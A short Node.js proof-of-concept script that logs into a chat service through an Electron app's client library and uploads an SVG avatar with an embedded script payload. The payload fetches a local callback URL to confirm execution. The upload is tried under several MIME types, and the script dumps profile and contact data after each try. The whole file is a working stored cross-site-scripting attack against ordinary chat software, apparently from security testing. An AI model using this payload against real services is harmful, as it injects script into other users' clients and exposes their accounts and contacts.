const { ChatClient } = require('./asar/electron/chat-client.js');
async function main(){
 const [host, portS, username, password] = process.argv.slice(2); const port=Number(portS);
 const c=new ChatClient({host,port});
 console.log('login', JSON.stringify(await c.login(username,password)));
 const svg = `<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><script>fetch('http://127.0.0.1:18080/avatar-xss')</script><rect width="64" height="64" fill="red"/></svg>`;
 for (const mime of ['image/svg+xml','text/html','image/png']) {
   try { console.log('upload', mime, JSON.stringify(await c.uploadAvatar(Buffer.from(svg).toString('base64'), mime))); }
   catch(e){ console.log('upload_err', mime, e.message); }
   console.log('me2', JSON.stringify(c.me));
   console.log('contacts', JSON.stringify(await c.getContacts()).slice(0,3000));
 }
}
main().catch(e=>{console.error('FATAL', e&&e.stack||e); process.exit(1);});
